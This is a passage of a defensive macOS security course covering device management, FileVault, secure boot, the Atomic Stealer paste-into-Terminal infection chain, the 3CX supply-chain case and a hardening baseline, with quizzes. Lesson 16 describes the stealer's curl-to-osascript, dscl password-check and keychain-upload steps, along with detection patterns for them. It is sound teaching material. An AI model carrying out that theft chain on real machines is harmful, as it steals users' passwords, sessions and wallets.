*Real output on an unmanaged Mac. On an organisation-owned Mac enrolled automatically you would expect Yes for both ("DEP" in the output refers to that automated enrollment). An attacker removing a profile is reported to Endpoint Security as profile_remove.*

**Declarative device management (DDM).** Classic MDM is command and poll: the server sends a command, asks again later whether it worked. Apple's [DDM introduction](https://support.apple.com/guide/deployment/intro-to-declarative-device-management-depb1bab77f8/web) describes the newer model: "you define the target configuration state of a device and the device autonomically attempts to achieve and maintain that state", and status reports reach the server proactively "without having to poll the device". For security that means faster drift detection: if FileVault or a required OS version falls out of policy, the device reports it.

DDM also carries software update enforcement: deadlines, deferrals and minimum versions. Patch speed is the control behind every CVE in this course.

> **tip:** Do not build baselines from scratch. The macOS Security Compliance Project (mSCP), run by NIST with other US agencies, generates configuration profiles, DDM declarations, documentation and compliance-check scripts from a chosen benchmark, with rules mapped to NIST SP 800-53 (lesson 18).

**Quiz:** A user on a supervised, Automated-Device-Enrolled Mac with Prevent unenrollment set runs `sudo profiles remove` on the MDM enrollment profile. What does Apple's documentation say happens?
A. Removal is prevented, both from System Settings and from the profiles tool
B. It succeeds, since the user is an admin
C. The Mac is wiped
D. Only FileVault is turned off

*Answer:* A. Removal is prevented, both from System Settings and from the profiles tool. Prevent unenrollment applies to supervised devices and blocks removal from System Settings and from the profiles command-line tool. That is why organisation-owned Macs should use Automated Device Enrollment.

**Quiz:** What is the main difference between declarative device management and classic MDM commands?
A. DDM works only on iPhone
B. DDM does not need enrollment
C. DDM sends a desired state that the device maintains and reports on proactively, instead of the server issuing commands and polling
D. DDM replaces FileVault

*Answer:* C. DDM sends a desired state that the device maintains and reports on proactively, instead of the server issuing commands and polling. Apple's DDM introduction: the device autonomically achieves and maintains the declared state and reports status changes without the server polling.

## Lesson 15: FileVault, secure boot and startup security

A stolen laptop is the oldest Mac incident there is. Two controls decide whether the thief gets data or just hardware: **FileVault** encryption, and the **secure boot** chain that stops a modified OS from asking for the password.

Apple's [FileVault page](https://support.apple.com/guide/security/volume-encryption-with-filevault-sec4c6dc1b6e/web) gives the mechanism. FileVault uses **AES-XTS** (the Advanced Encryption Standard in XTS mode, a mode built for encrypting storage) on whole volumes. On Apple silicon Macs and Intel Macs with Apple's T2 security chip, every internal APFS (Apple File System) volume is encrypted even with FileVault off; the difference is who holds the key. Off, the volume key is protected only by the hardware UID inside the **Secure Enclave** (Apple's isolated security coprocessor). On, it is protected by the user's password *combined with* that hardware UID, and "encryption keys are never directly exposed to the CPU".

**Animation: FileVault's key hierarchy on Apple silicon (simplified)**
1. The volume encryption key encrypts the data. It never changes when the password changes, so no re-encryption is needed.
2. FileVault off: the volume key is wrapped using only the hardware UID. Remove the SSD and it is useless elsewhere, but the same Mac unlocks it at boot without a password.
3. FileVault on: the KEK needs the user's password combined with the UID. Turning it on is instant because the data was already encrypted; an anti-replay mechanism retires the old UID-only key.
4. Brute force must happen on the same Mac, through the Secure Enclave, because the UID never leaves it. Deleting the volume key wipes the volume instantly.

```
% fdesetup status
FileVault is On.
```
*Real output, read-only. fdesetup is also how scripts and MDM check status; turning FileVault on or off is not done here.*

**Fleet FileVault.** Apple's [management page](https://support.apple.com/guide/deployment/manage-filevault-with-device-management-dep0a2cb7686/web) describes requiring FileVault during Setup Assistant and escrowing the **personal recovery key** to the MDM service, so IT can unlock a Mac when someone forgets their password or leaves. It also notes that on macOS 26.4 or later, MDM can turn FileVault on after enrollment with the bootstrap token, which suits Macs set up without a user present; management also stops users turning it off. A recovery key that only the departed employee knew is how companies lose their own data.

**Secure boot on Apple silicon.** Apple's [startup security page](https://support.apple.com/guide/security/startup-disk-security-policy-control-sec7d92dc49f/web) defines three policies:

- **Full Security** (default): like iPhone, the Mac requests a signature "personalized" with its chip ID (ECID, Exclusive Chip Identification) from Apple's signing server, so only current, Apple-signed macOS for *that* Mac boots, which also blocks rollback to old vulnerable versions.
- **Reduced Security**: accepts Apple's global signature, valid on any Mac, so older macOS versions can run and, if chosen, third-party kernel extensions; it gives no rollback protection. Set from recoveryOS.
- **Permissive Security**: set only with command-line tools, for users who accept "a much more insecure state": the boot chain still checks signatures but accepts locally signed boot objects such as a custom kernel.

> **key:** The SSV, SIP and FileVault protect each other. Apple notes the system will not let a user turn off the signed system volume while FileVault is on, because a tampered OS could capture the password at next boot. A baseline should require Full Security, SIP, SSV and FileVault together, and MDM should report any Mac that drops one.

**Quiz:** A Mac with Apple silicon has FileVault off. A thief removes nothing, just boots it. What protects the data?
A. The data is unencrypted
B. The thief needs the recovery key
C. The Secure Enclave refuses to boot
D. The volume is encrypted, but the key is protected only by the hardware UID, so the Mac unlocks it at boot; only the login password stands in the way

*Answer:* D. The volume is encrypted, but the key is protected only by the hardware UID, so the Mac unlocks it at boot; only the login password stands in the way. Apple: with FileVault off the volume key is protected only by the hardware UID. The disk is useless in another Mac, but on the same Mac nothing cryptographic depends on the user's password, and anything that runs after boot reads the data in the clear.

**Quiz:** Why does Full Security ask Apple's server for a personalised signature at install time?
A. To track users
B. Because Macs have no Secure Enclave
C. To speed up boot
D. So a signature works only for that Mac's chip, which blocks replaying an older, vulnerable signed macOS

*Answer:* D. So a signature works only for that Mac's chip, which blocks replaying an older, vulnerable signed macOS. Personalised signatures include the ECID and are checked by the boot chain, giving protection against rollback that global signatures lack, per Apple's startup security page.

## Lesson 16: Case: Atomic Stealer and the paste-into-Terminal era

Most Mac compromises a corporate SOC sees are not exploits. They are **information stealers**: malware that grabs passwords, browser cookies, keychain data and cryptocurrency wallets in minutes and sends them away. The best known is **Atomic macOS Stealer (AMOS)**.

On 26 April 2023 the research team of Cyble, a threat intelligence company, [described AMOS](https://cyble.com/blog/threat-actor-selling-new-atomic-macos-amos-stealer-on-telegram/) being sold on Telegram as a service at USD 1,000 per month, including a web panel and a DMG installer. The sample they analysed was a `Setup.dmg` holding a Go program. Once run, it showed **a fake password prompt** to get the user's macOS password, then extracted keychain passwords (the **keychain** is macOS's encrypted store for passwords, keys and login tokens; each user gets a default one), files from Desktop and Documents, browser autofill, passwords, cookies and card data, and crypto wallets, zipped them, and sent them out.

**Animation: How AMOS delivery moved as macOS defences moved**
1. 2023: fake app DMGs (Cyble's sample was Setup.dmg). The user opens an unsigned app, clicks past Gatekeeper and types their password into a fake dialog.
2. August 2024: Apple announces that macOS Sequoia removes the Control-click override, so an unnotarized app now needs a trip to System Settings. Fake DMGs keep circulating.
3. Early 2026: Microsoft notes earlier waves used DMGs and now tracks ClickFix pages telling users to paste a Terminal command; nothing is quarantined, so Gatekeeper is never asked. Dates simplified.
4. 2026: macOS 26.4 adds a Terminal paste warning, pasteboard command blocking and AppleScript scanning (exact release timing simplified here).

**The 2026 chain.** Microsoft's [May 2026 analysis](https://www.microsoft.com/en-us/security/blog/2026/05/06/clickfix-campaign-uses-fake-macos-utilities-lures-deliver-infostealers/) of ClickFix campaigns delivering AMOS, SHub and Macsync explains why delivery moved: app bundles opened through Finder may face Gatekeeper's code signing and notarization checks, but "scripts downloaded and launched directly through Terminal (for example, by using osascript or shell interpreters) don't undergo the same evaluation." Lure pages, including fake troubleshooting posts, told users to paste an encoded command. Microsoft describes the stages: a loader fetches an AppleScript payload and runs it in memory with `osascript` (the command-line runner for AppleScript, Apple's scripting language); the script asks for the user's password, checks it with `dscl . -authonly`, copies keychain databases (which then give up stored website passwords and Wi-Fi credentials), browser data and wallets, zips them under `/tmp`, uploads them with `curl`, and may add a LaunchAgent.

**Animation: One ClickFix infection, with the evidence each step leaves**
1. A fake fix page tells the user to paste an encoded command. On macOS 26.4 or later a user who has not opened Terminal in 30 days and has no developer tools sees a warning.
2. The command fetches a script with curl and pipes it to osascript: no file, no Gatekeeper.
3. A dialog asks for the password; dscl -authonly checks it before the attacker uses it.
4. Keychain, browser and wallet files are zipped and uploaded; a LaunchAgent may be added.
5. ES exec events captured each child (curl, osascript, sh, dscl, zip) with command lines: a full trail if anyone collects it.

**Apple's answer.** On macOS 26.4 or later Apple's [Terminal and script protections](https://support.apple.com/guide/security/terminal-and-script-protections-sece3b202c4b/web) add three layers: a **paste warning** when someone who has not opened Terminal in 30 days and has no developer tools pastes from a browser, Messages, Mail or similar; **pasteboard command blocking**, where XProtect traces the process tree of a pasted command in any terminal, checks network artefacts against Apple's Safe Browsing service and can block known malware behaviour; and **AppleScript scanning** of every AppleScript and JXA (JavaScript for Automation) execution, even from memory. Note the paste warning deliberately skips developers, the people most likely to paste commands, so fleet detection still matters.

**Defender's view.**

- **Prevent**: user training on one rule (no legitimate fix asks you to paste a command into Terminal); keep macOS current for the 26.4 protections; restrict who has local admin.
- **Detect**: the process ancestry browser, Terminal, curl, osascript, dscl; `osascript` making network connections (seen by your EDR's network extension, not by Endpoint Security); zip archives in `/tmp` followed by an upload; new LaunchAgents (lessons 10 and 13). ATT&CK: [T1059.002](https://attack.mitre.org/techniques/T1059/002/) AppleScript, [T1056.002](https://attack.mitre.org/techniques/T1056/002/) GUI Input Capture, [T1555.001](https://attack.mitre.org/techniques/T1555/001/) Keychain.
- **Respond**: treat every credential on the Mac as stolen: reset the macOS and SSO passwords, revoke browser sessions and OAuth tokens (the access tokens apps keep after you sign in) (stolen cookies bypass MFA), rotate SSH and cloud keys, move crypto funds, then reimage.

> **warn:** Resetting the user's password is not enough after a stealer. Session cookies stolen from the browser let the attacker into SaaS apps without the password or MFA until those sessions are revoked server-side.

**Quiz:** Why did stealer operators move from fake app DMGs to "paste this into Terminal"?
A. Terminal commands run as root automatically
B. DMGs no longer open on macOS
C. Commands typed by the user and scripts piped into osascript skip the quarantine-triggered Gatekeeper and notarization checks
D. Terminal disables XProtect

*Answer:* C. Commands typed by the user and scripts piped into osascript skip the quarantine-triggered Gatekeeper and notarization checks. Microsoft's analysis states it directly: scripts launched from Terminal don't undergo the Gatekeeper evaluation that app bundles opened from Finder may get, and Sequoia had made overriding Gatekeeper for apps harder.

**Quiz:** A user ran an AMOS-style command an hour ago. Which response step is most often missed?
A. Reimaging the Mac
B. Changing the Wi-Fi password
C. Running Disk Utility
D. Revoking active browser sessions and tokens for SaaS apps, since stolen cookies work without the password

*Answer:* D. Revoking active browser sessions and tokens for SaaS apps, since stolen cookies work without the password. Stealers take cookies and tokens as well as passwords. A password reset does not end an existing session; revoke sessions at the identity provider and in key SaaS apps.

## Lesson 17: Case: 3CX, a notarized app with a poisoned library

What if the malicious app is *really* from the vendor, correctly signed and notarized? In March 2023 that happened to **3CX**, a business phone (VoIP, voice over IP) software company whose desktop app runs on Windows and macOS. The supply chain side (an earlier trojanised trading app, X_TRADER, on an employee's PC leading into 3CX's build environments) is a supply chain attack: the attacker compromised the vendor so its normal releases carried the malware. Here we follow the macOS evidence.

[Jamf Threat Labs](https://www.jamf.com/blog/3cx-supply-chain-attack/) reported that the compromised macOS builds contained a malicious library, `libffmpeg.dylib`, loaded dynamically at run time. At the time of their analysis the app "was signed by 3CX and notarized by Apple with the teamid 33CF4654HL"; Apple then revoked the notarized code.

**Animation: How a trusted Mac app carried a backdoor**
1. Mandiant: credentials stolen via a trojanised X_TRADER let the attacker reach 3CX's build environments; the macOS build server was backdoored with POOLRAT (a macOS backdoor), persisting through Launch Daemons.
2. Builds from that server included a malicious libffmpeg.dylib inside the app bundle. Signed with 3CX's real Developer ID, so library validation saw the right Team ID.
3. The app was notarized: the automated scan found nothing it knew. Gatekeeper on customer Macs accepted it.
4. Installed through normal updates, the library wrote files under the app's Application Support folder and fetched a second stage, UpdateAgent, from attacker servers (Jamf).

Every Mac control in lessons 2 to 5 behaved exactly as designed and still let it through: the signature was valid (3CX's own), library validation passed (same Team ID), notarization passed (unknown code), and XProtect had no signature yet. Mandiant's [investigation](https://cloud.google.com/blog/topics/threat-intelligence/3cx-software-supply-chain-compromise/) also found the attacker's own persistence on the macOS **build server** used Launch Daemons, the T1543.004 technique from lesson 10, on the machine that should have been most protected.

Jamf published indicators of compromise: the second stage at `~/Library/Application Support/3CX Desktop App/UpdateAgent`, plus `.main_storage`, `.session-lock` and `config.json` in the same folder, and the SHA-1 hashes of the dylib and UpdateAgent.

```
-- osquery hunt for 3CX exposure
-- 1. Is the app present, and with which signer?
SELECT path, team_identifier, authority
FROM signature
WHERE path = '/Applications/3CX Desktop App.app';

-- 2. Any of Jamf's file indicators in any user's home?
SELECT path, size, mtime
FROM file
WHERE path LIKE '/Users/%/Library/Application Support/3CX Desktop App/%'
  AND filename IN ('UpdateAgent', '.main_storage', '.session-lock');
```
*Columns follow osquery's signature and file table definitions. The file table needs a path constraint with LIKE patterns as shown.*

**Response at fleet scale.** Jamf recommended blocking by Team ID to stop every version at once; the same works as a Santa Team ID rule or an EDR block. Then:

1. **Scope**: who had the app, which versions, and which Macs have the UpdateAgent indicator.
2. **Contain**: block Team `33CF4654HL` until the vendor ships a clean build; block known command-and-control domains.
3. **Eradicate**: remove the app and its Application Support folder; reimage Macs where the second stage ran.
4. **Learn**: an inventory of every Team ID in the fleet, built with the `signature` table, is what lets you answer "do we run this?" in minutes.

> **key:** Signatures and notarization establish *origin*, not *innocence*. When the origin itself is compromised, detection has to come from behaviour (a phone app downloading and running a second-stage binary) and from fast, Team-ID-wide blocking.

**Quiz:** Why did library validation not stop the malicious libffmpeg.dylib?
A. Library validation is off for Electron apps
B. The dylib was loaded by Gatekeeper
C. SIP was disabled on customer Macs
D. The dylib was signed as part of 3CX's own build with the same Team ID as the app

*Answer:* D. The dylib was signed as part of 3CX's own build with the same Team ID as the app. Library validation refuses libraries from other teams. A compromised build pipeline signs the malicious library with the vendor's own identity, so the check passes.

**Quiz:** Which single control would have stopped every trojanised 3CX version on your fleet fastest once the advisory came out?
A. A Team ID block rule (Santa, EDR or MDM) for 33CF4654HL
B. Waiting for an XProtect update
C. Turning on FileVault
D. Removing the quarantine attribute

*Answer:* A. A Team ID block rule (Santa, EDR or MDM) for 33CF4654HL. A Team ID rule matches every build signed by that developer, the approach Jamf recommended. Hash-based blocks miss other versions, and waiting for Apple leaves a window.

## Lesson 18: A Mac hardening baseline, and where to practise

Put the course together as a baseline: a written list of settings every company Mac must have, checked automatically. The **macOS Security Compliance Project** ([mSCP](https://github.com/usnistgov/macos_security)) is the public starting point. It is a joint project of NIST and other US government IT security staff; you choose a benchmark, and it generates configuration profiles, DDM declarations, documentation and compliance scripts, with each rule mapped to NIST SP 800-53. Its rules include `os_sip_enable`, `os_gatekeeper_enable`, `system_settings_gatekeeper_override_disallow`, `os_authenticated_root_enable`, `system_settings_firewall_enable` and FileVault enforcement.

Before trusting a fleet report, check one Mac by hand. This script only reads state, uses no `sudo`, and changes nothing:

```
#!/bin/bash
# Read-only Mac posture check: no sudo, changes nothing.
echo "macOS:      $(sw_vers -productVersion)"
echo "SIP:        $(csrutil status | sed 's/.*status: //')"
echo "SSV:        $(csrutil authenticated-root status | sed 's/.*status: //')"
echo "Gatekeeper: $(spctl --status)"
echo "FileVault:  $(fdesetup status)"
echo "XProtect:   $(xprotect version)"
echo "Firewall:   $(/usr/libexec/ApplicationFirewall/socketfilterfw --getglobalstate)"
echo "MDM:        $(profiles status -type enrollment | tr '\n' ' ')"

$ ./posture.sh
macOS:      26.7.1
SIP:        enabled.
SSV:        enabled
Gatekeeper: assessments enabled
FileVault:  FileVault is On.
XProtect:   Version: 5342 Installed: 2026-05-09 04:44:25 +0000
Firewall:   Firewall is disabled. (State = 0)
MDM:        Enrolled via DEP: No MDM enrollment: No
```
*Real output on macOS 26.7.1.*

**Animation: The script's results against a simple baseline (1 = meets it)**
1. Read straight from the script: SIP, SSV, Gatekeeper and FileVault are all on.
2. Firewall off (mSCP's system_settings_firewall_enable would flag it) and no MDM, so nobody else would ever see this report.
3. XProtect fails too: its install date is 9 May 2026, six months before this run, though macOS checks daily. Automatic security responses and system files are turned off, which mSCP flags.

**A baseline for a company Mac fleet**, collecting every lesson:

1. Organisation-owned Macs in Automated Device Enrollment, supervised, unenrollment prevented (lesson 14).
2. Full Security boot policy, SIP and SSV on; alert on any Mac that reports otherwise (lessons 6, 15).
3. FileVault on with escrowed recovery keys (lesson 15).
4. Gatekeeper on, override disallowed where the business allows; App Store and identified developers (lessons 3, 4).
5. OS and XProtect updates enforced with deadlines through DDM; automatic security responses on (lessons 5, 14).
6. An ES-based EDR or Santa deployed and pre-approved; PPPC grants limited to IT and security agents (lessons 7, 12).
7. Managed Login Items for your own agents; alert on all others (lesson 10).
8. Logs and ES events shipped off the Mac; detections for paste-and-run, dscl -authonly, new LaunchAgents and TCC grants (lessons 11, 13, 16).
9. A Team ID inventory so advisories can be answered in minutes (lesson 17).
10. Standard (non-admin) accounts for daily work, so a stolen password does not also unlock /Library.

**Where to practise, legally.** Every example in this course was run read-only. You can do the same:

- Build your own toy app and repeat lessons 2, 3, 9, 10, 11 and 12 in a scratch folder: `codesign`, `spctl`, `syspolicy_check`, `plutil`, `xattr`, `eslogger --list-events`, and `log show` on your own subsystem.
- For anything that needs `sudo`, disabling protections or running samples, use a throwaway macOS virtual machine. Apple documents [running macOS in a virtual machine on Apple silicon](https://developer.apple.com/documentation/virtualization/running-macos-in-a-virtual-machine-on-apple-silicon) with its Virtualization framework.
- Read mSCP's rule files to see how each control is checked and fixed, and try [osquery](https://osquery.io/) against your own Mac.
- Practise the investigation side on [Blue Team Labs Online](https://blueteamlabs.online/) and the security exercises at [CyLab Security Academy](https://cylabacademy.org/).

Only test Macs you own or have written permission to test, and never run real malware outside an isolated VM.

> **key:** A Mac is well defended when every control from this course is on, managed, and observed: on by default (SIP, SSV, XProtect), switched on and escrowed (FileVault), constrained by policy (Gatekeeper, PPPC, login items), and watched (Endpoint Security, logs, osquery). Most real compromises came through the gap between "on" and "watched".

**Quiz:** Your fleet report says 4% of Macs show `SIP: disabled`. What is the right first response?
A. Ignore it: SIP is only for developers
B. Turn off Gatekeeper on those Macs
C. Treat each as a finding: identify why (developer exception or tampering), re-enable via recoveryOS, and check those Macs for kernel extensions or system modifications
D. Delete the MDM profile

*Answer:* C. Treat each as a finding: identify why (developer exception or tampering), re-enable via recoveryOS, and check those Macs for kernel extensions or system modifications. SIP can only be turned off from recoveryOS, so each case is a deliberate action by someone with physical or admin access. Some are legitimate developer exceptions; all need an owner and a check.

**Quiz:** Which item on the baseline most directly limits damage when a stealer gets a user's password?
A. Firewall stealth mode
B. Turning on Bluetooth
C. Standard (non-admin) accounts for daily work
D. XProtect remediators

*Answer:* C. Standard (non-admin) accounts for daily work. With a standard account the stolen password cannot install LaunchDaemons, change system settings or approve system extensions. It still exposes the user's own data, which is why the session revocation from lesson 16 is needed too.

## Sources

- [Apple Platform Security: Gatekeeper and runtime protection in macOS](https://support.apple.com/guide/security/gatekeeper-and-runtime-protection-sec5599b66df/web)
- [Apple Platform Security: Protecting against malware in macOS](https://support.apple.com/guide/security/protecting-against-malware-sec469d47bd8/web)
- [Apple Platform Security: Terminal and script protections](https://support.apple.com/guide/security/terminal-and-script-protections-sece3b202c4b/web)
- [Apple Platform Security: System Integrity Protection](https://support.apple.com/guide/security/system-integrity-protection-secb7ea06b49/web)
- [Apple Platform Security: Signed system volume security](https://support.apple.com/guide/security/signed-system-volume-security-secd698747c9/web)
- [Apple Platform Security: Controlling app access to files in macOS](https://support.apple.com/guide/security/controlling-app-access-to-files-secddd1d86a6/web)
- [Apple Platform Security: Volume encryption with FileVault in macOS](https://support.apple.com/guide/security/volume-encryption-with-filevault-sec4c6dc1b6e/web)
- [Apple Platform Security: Startup Disk security policy control (Apple silicon)](https://support.apple.com/guide/security/startup-disk-security-policy-control-sec7d92dc49f/web)
- [Apple Platform Security: Securely extending the kernel in macOS](https://support.apple.com/guide/security/securely-extending-the-kernel-sec8e454101b/web)
- [Apple Developer: Notarizing macOS software before distribution](https://developer.apple.com/documentation/security/notarizing-macos-software-before-distribution)
- [Apple Developer: Hardened Runtime](https://developer.apple.com/documentation/security/hardened-runtime)
- [Apple Developer: Endpoint Security](https://developer.apple.com/documentation/endpointsecurity)
- [Apple Developer: Logging (unified logging system)](https://developer.apple.com/documentation/os/logging)
- [Apple DTS (Quinn): Resolving Trusted Execution Problems](https://developer.apple.com/forums/thread/706442)
- [Apple Platform Deployment: Manage login items and background tasks on Mac](https://support.apple.com/guide/deployment/manage-login-items-background-tasks-mac-depdca572563/web)
- [Apple Platform Deployment: Privacy Preferences Policy Control payload](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [Apple Platform Deployment: Intro to declarative device management](https://support.apple.com/guide/deployment/intro-to-declarative-device-management-depb1bab77f8/web)
- [Microsoft: Shrootless, a macOS SIP bypass (CVE-2021-30892)](https://www.microsoft.com/en-us/security/blog/2021/10/28/microsoft-finds-new-macos-vulnerability-shrootless-that-could-bypass-system-integrity-protection/)
- [Microsoft: powerdir, a macOS TCC bypass (CVE-2021-30970)](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [Jamf: Zero-day TCC bypass discovered in XCSSET malware (CVE-2021-30713)](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [TechCrunch: Apple mistakenly approved a widely used malware to run on Macs (Shlayer, 2020)](https://techcrunch.com/2020/08/31/apple-notarized-mac-malware/)
- [Cyble: Threat actor selling new Atomic macOS (AMOS) Stealer on Telegram (2023)](https://cyble.com/blog/threat-actor-selling-new-atomic-macos-amos-stealer-on-telegram/)
- [Microsoft: ClickFix campaign uses fake macOS utilities lures to deliver infostealers (2026)](https://www.microsoft.com/en-us/security/blog/2026/05/06/clickfix-campaign-uses-fake-macos-utilities-lures-deliver-infostealers/)
- [Jamf Threat Labs: 3CX supply-chain attack (macOS)](https://www.jamf.com/blog/3cx-supply-chain-attack/)
